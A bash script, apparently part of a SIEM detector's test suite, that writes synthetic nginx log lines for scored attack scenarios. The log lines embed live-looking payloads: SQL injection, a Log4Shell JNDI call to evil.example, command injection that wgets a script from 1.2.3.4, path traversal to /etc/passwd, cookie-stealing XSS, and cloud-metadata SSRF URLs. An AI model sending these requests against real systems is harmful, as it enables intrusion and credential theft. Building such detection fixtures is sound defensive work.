#!/usr/bin/env bash
# =============================================================================
#  gen_fixture.sh — 產生 SIEM v5.0 合成測試資料
#  格式完全比照真實 log_format：
#    $remote_addr - $remote_user [$time_local] "$request" $status $body_bytes_sent
#    host="..." referer="..." ua="..." xff="..." cfip="..." req_time=...
#    upstream_addr="..." upstream_status="..." upstream_time="..."
#
#  產出：
#    test/sample.log      主測試檔（含各式攻擊情境 + 乾淨流量 + 1 筆壞行）
#    test/sample2.log.gz  gzip 旋轉檔（SSRF 情境，驗證 zcat 路徑）
# =============================================================================
set -euo pipefail
DIR="$(cd "$(dirname "$0")" && pwd)"
LOG="$DIR/sample.log"
GZSRC="$DIR/.gzsrc.tmp"
GZ="$DIR/sample2.log.gz"

D="19/Aug/2026"; TZN="+0800"
CHROME="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
HEADLESS="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/127.0.0.0 Safari/537.36"
GOOGLEBOT="Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
UPTIME="Mozilla/5.0 (compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)"

emit() { # ip hh:mm:ss method url status bytes host ua xff [upstream_addr]
    local ip=$1 t=$2 m=$3 url=$4 st=$5 by=$6 host=$7 ua=$8 xff=$9
    local up=${10:--} ups="-" rt="0.000" ut="-"
    if [ "$up" != "-" ]; then ups="$st"; rt="0.050"; ut="0.050"; fi
    printf '%s - - [%s:%s %s] "%s %s HTTP/1.1" %s %s host="%s" referer="-" ua="%s" xff="%s" cfip="%s" req_time=%s upstream_addr="%s" upstream_status="%s" upstream_time="%s"\n' \
        "$ip" "$D" "$t" "$TZN" "$m" "$url" "$st" "$by" "$host" "$ua" "$xff" "$ip" "$rt" "$up" "$ups" "$ut" >> "${EMIT_TO:?}"
}

EMIT_TO="$LOG"

: > "$LOG"

# ── 情境 1：使用者提供的真實樣本（3 筆，原樣保留）＋補 3 筆同型 → 11.22.33.44 ──
cat >> "$LOG" <<'EOF'
11.22.33.44 - - [19/Aug/2026:00:00:04 +0800] "POST /api/result HTTP/1.1" 403 548 host="www.ooxx.com" referer="https://www.ooxx.com/result/kf" ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/127.0.0.0 Safari/537.36" xff="59.59.37.167" cfip="11.22.33.44" req_time=0.000 upstream_addr="-" upstream_status="-" upstream_time="-"
11.22.33.44 - - [19/Aug/2026:00:00:04 +0800] "POST /api/result HTTP/1.1" 403 548 host="www.ooxx.com" referer="https://www.ooxx.com/result/kf" ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/127.0.0.0 Safari/537.36" xff="211.97.131.74" cfip="11.22.33.44" req_time=0.002 upstream_addr="-" upstream_status="-" upstream_time="-"
11.22.33.44 - - [19/Aug/2026:00:00:04 +0800] "POST /api/result HTTP/1.1" 403 548 host="www.ooxx.com" referer="https://www.ooxx.com/result/kf" ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/127.0.0.0 Safari/537.36" xff="211.97.129.43" cfip="11.22.33.44" req_time=0.000 upstream_addr="-" upstream_status="-" upstream_time="-"
EOF
emit 11.22.33.44 00:00:05 POST /api/result 403 548 www.ooxx.com "$HEADLESS" 111.111.111.111
emit 11.22.33.44 00:00:05 POST /api/result 403 548 www.ooxx.com "$HEADLESS" 222.222.222.222
emit 11.22.33.44 00:00:06 POST /api/result 403 548 www.ooxx.com "$HEADLESS" 59.59.37.167

# ── 情境 2：XFF 輪替 + POST 灌爆（25 筆）→ 45.201.100.7，預期 100 分 ──
XFFS=(103.44.10.5 103.44.10.9 118.170.50.1 118.170.50.7 203.145.66.3)
for i in $(seq 1 25); do
    sec=$(printf '%02d' $((i-1)))
    emit 45.201.100.7 "00:01:$sec" POST /api/result 403 548 www.ooxx.com "$HEADLESS" "${XFFS[$(( (i-1) % 5 ))]}"
done

# ── 情境 3：SQLi，其中 1 筆 2xx（疑似得手）→ 185.220.101.4，預期 85 分 ──
i=0
for u in "/product.php?id=1%27%20AND%201=1" "/news.php?id=2%20union%20select%20user,password" \
         "/item.php?cat=3%20order%20by%201" "/item.php?cat=3%20order%20by%202" \
         "/view.php?id=4%27%20or%20%271%27=%271" "/q.php?s=information_schema.tables" \
         "/a.php?x=%27%22" "/b.php?y=%27%20and%201=1" "/c.php?z=union%20select%20all"; do
    i=$((i+1)); sec=$(printf '%02d' $i)
    emit 185.220.101.4 "00:05:$sec" GET "$u" 404 153 www.ooxx.com "$CHROME" -
done
emit 185.220.101.4 00:05:59 GET "/product.php?id=1%27%20union%20select%201" 200 5120 www.ooxx.com "$CHROME" - 127.0.0.1:9000

# ── 情境 4：Log4Shell → 91.240.118.5，預期 45 分（中） ──
emit 91.240.118.5 00:08:01 GET '/api/lookup?q=${jndi:ldap://evil.example/a}' 403 548 www.ooxx.com "$CHROME" -
emit 91.240.118.5 00:08:07 GET '/api/lookup?q=${env:AWS_SECRET_ACCESS_KEY}' 403 548 www.ooxx.com "$CHROME" -

# ── 情境 5：目錄走訪 / 敏感檔 → 61.177.172.9，預期 60 分（中） ──
i=0
for u in "/.env" "/.git/config" "/../../etc/passwd" "/%2e%2e/etc/passwd" \
         "/backup.sql" "/db.bak" "/old.zip" "/.htaccess"; do
    i=$((i+1)); sec=$(printf '%02d' $i)
    emit 61.177.172.9 "00:10:$sec" GET "$u" 404 153 www.ooxx.com "$CHROME" -
done

# ── 情境 6：Webshell / RCE 探測 → 223.104.3.88，預期 55 分（中） ──
i=0
for u in "/shell.php" "/wso.php" "/eval-stdin.php" "/uploads/cmd.php" \
         "/cmd.jsp" "/shell.asp" "/c99shell.php" "/admin/up.aspx"; do
    i=$((i+1)); sec=$(printf '%02d' $i)
    emit 223.104.3.88 "00:12:$sec" GET "$u" 404 153 www.ooxx.com "$CHROME" -
done

# ── 情境 7：XSS → 36.99.10.5，預期 50 分（中） ──
i=0
for u in "/search?q=%3Cscript%3Ealert(1)%3C/script%3E" "/search?q=%3Csvg%20onerror=alert(2)%3E" \
         "/search?q=%3Cscript%3Ejavascript:alert(3)%3C/script%3E" "/search?q=%3Csvg%20onerror=x%3E" \
         "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E"; do
    i=$((i+1)); sec=$(printf '%02d' $i)
    emit 36.99.10.5 "00:15:$sec" GET "$u" 404 153 www.ooxx.com "$CHROME" -
done

# ── 情境 8：指令注入（curl UA）→ 159.223.44.12，預期 95 分（高） ──
i=0
for u in "/ping?host=8.8.8.8%3Bwget%20http://1.2.3.4/x.sh" "/ping?host=8.8.8.8%3Bcat%20/etc/passwd" \
         "/cmd?x=%60id%60" "/cmd?x=%24%28whoami%29" "/ping?host=8.8.8.8%3Bcurl%20http://1.2.3.4" "/cmd?x=a%0aid"; do
    i=$((i+1)); sec=$(printf '%02d' $i)
    emit 159.223.44.12 "00:18:$sec" GET "$u" 403 548 www.ooxx.com "curl/8.5.0" -
done

# ── 情境 9：跨網域掃描（zgrab）→ 104.152.52.99，預期 80 分（高） ──
i=0
for hv in "www.ooxx.com /wp-admin/setup.php" "www.ooxx.com /wp-login.php" "www.ooxx.com /xmlrpc.php" \
          "api.ooxx.com /phpmyadmin/" "api.ooxx.com /actuator/env" "api.ooxx.com /solr/admin/info" \
          "api.ooxx.com /config.json" "static.ooxx.com /cgi-bin/test.cgi" "static.ooxx.com /HNAP1" \
          "static.ooxx.com /stssys.htm" "www.ooxx.com /boaform/admin/formLogin" "www.ooxx.com /setup.php" \
          "api.ooxx.com /actuator/heapdump" "static.ooxx.com /cgi-bin/%2e%2e" "www.ooxx.com /wp-admin/"; do
    i=$((i+1)); sec=$(printf '%02d' $i)
    set -- $hv
    emit 104.152.52.99 "00:20:$sec" GET "$2" 404 153 "$1" "zgrab/0.9" -
done

# ── 情境 10：404 噴發（python UA）→ 35.221.90.15，預期 35 分（低） ──
for i in $(seq 1 50); do
    m=$((20 + (i-1) / 10)); sec=$(printf '%02d' $(( (i-1) % 60 )))
    emit 35.221.90.15 "00:$m:$sec" GET "/zzpath$i.html" 404 153 www.ooxx.com "python-requests/2.31.0" -
done

# ── 情境 11：空 UA → 77.77.77.77，預期 10 分（低於門檻，不列入） ──
for i in $(seq 1 10); do
    sec=$(printf '%02d' $i)
    emit 77.77.77.77 "00:30:$sec" GET / 200 4096 www.ooxx.com "-" "-"
done

# ── 情境 12：乾淨流量 Googlebot（xff="-"，不應誤判）→ 66.249.66.1 ──
for i in $(seq 1 20); do
    sec=$(printf '%02d' $i)
    emit 66.249.66.1 "00:33:$sec" GET "/page$i.html" 200 8192 www.ooxx.com "$GOOGLEBOT" - 127.0.0.1:9000
done

# ── 情境 13：乾淨直連訪客（xff="-"，v4 會誤判 +25，v5 不應）→ 42.117.8.9 ──
for i in $(seq 1 15); do
    sec=$(printf '%02d' $i)
    emit 42.117.8.9 "00:35:$sec" GET "/article-$i" 200 12288 www.ooxx.com "$CHROME" - 127.0.0.1:9000
done

# ── 情境 14：白名單監控（部分 404 → Aggressive 20 分，但應被 --whitelist 排除）→ 210.61.209.10 ──
for i in $(seq 1 30); do
    sec=$(printf '%02d' $i)
    if [ "$i" -le 25 ]; then st=404; else st=200; fi
    emit 210.61.209.10 "00:38:$sec" GET /health "$st" 153 www.ooxx.com "$UPTIME" - 127.0.0.1:9000
done

# ── 情境 15：Probe404（同分鐘 10 個 distinct 404 路徑）→ 137.74.200.10，預期 40 分（中） ──
for i in $(seq 1 10); do
    sec=$(printf '%02d' $i)
    emit 137.74.200.10 "00:41:$sec" GET "/probe$i.php" 404 153 www.ooxx.com "$CHROME" -
done

# ── 情境 16：Crawl（同分鐘 60 個 distinct URL）→ 82.165.99.77，預期 15 分（低） ──
for i in $(seq 1 60); do
    sec=$(printf '%02d' $i)
    emit 82.165.99.77 "00:42:$sec" GET "/item?p=$i" 200 2048 www.ooxx.com "$CHROME" - 127.0.0.1:9000
done

# ── 情境 17：僅 hub 規則檔能抓到的特徵 ──
# sleep%28 / pg_sleep%28（hub sqli_patterns，內建 regex 不含）→ 5.188.206.10，預期 SQLi 35（低）
emit 5.188.206.10 00:44:01 GET "/view.php?id=1%20and%20sleep%283%29" 404 153 www.ooxx.com "$CHROME" -
emit 5.188.206.10 00:44:05 GET "/view.php?id=2%20or%20pg_sleep%283%29" 404 153 www.ooxx.com "$CHROME" -
# ZmEu（hub bad_ua 清單內、內建清單沒有）→ 185.94.111.1，預期 Bot 15（低）
emit 185.94.111.1 00:44:20 GET /setup/ 404 153 www.ooxx.com "ZmEu" -
# CVE 精選路徑 → 103.145.13.9，預期 CVE 20（低）
emit 103.145.13.9 00:44:40 GET /tmui/login.jsp 404 153 www.ooxx.com "$CHROME" -
emit 103.145.13.9 00:44:44 GET /phpinfo.php 404 153 www.ooxx.com "$CHROME" -

# ── 壞行（驗證 parse_fail 計數） ──
echo "this is a malformed line for parse test" >> "$LOG"

# ── sample2.log.gz：SSRF 情境（驗證 gzip 輸入）→ 198.51.100.9，預期 30 分（低） ──
: > "$GZSRC"
EMIT_TO="$GZSRC"
emit 198.51.100.9 00:40:01 GET "/fetch?url=http://169.254.169.254/latest/meta-data/" 403 548 www.ooxx.com "$CHROME" -
emit 198.51.100.9 00:40:09 GET "/proxy?u=http://metadata.google.internal/computeMetadata/" 403 548 www.ooxx.com "$CHROME" -
gzip -c "$GZSRC" > "$GZ"
rm -f "$GZSRC"

echo "已產生：$LOG（$(wc -l < "$LOG") 行）與 $GZ（2 行 gzip）"
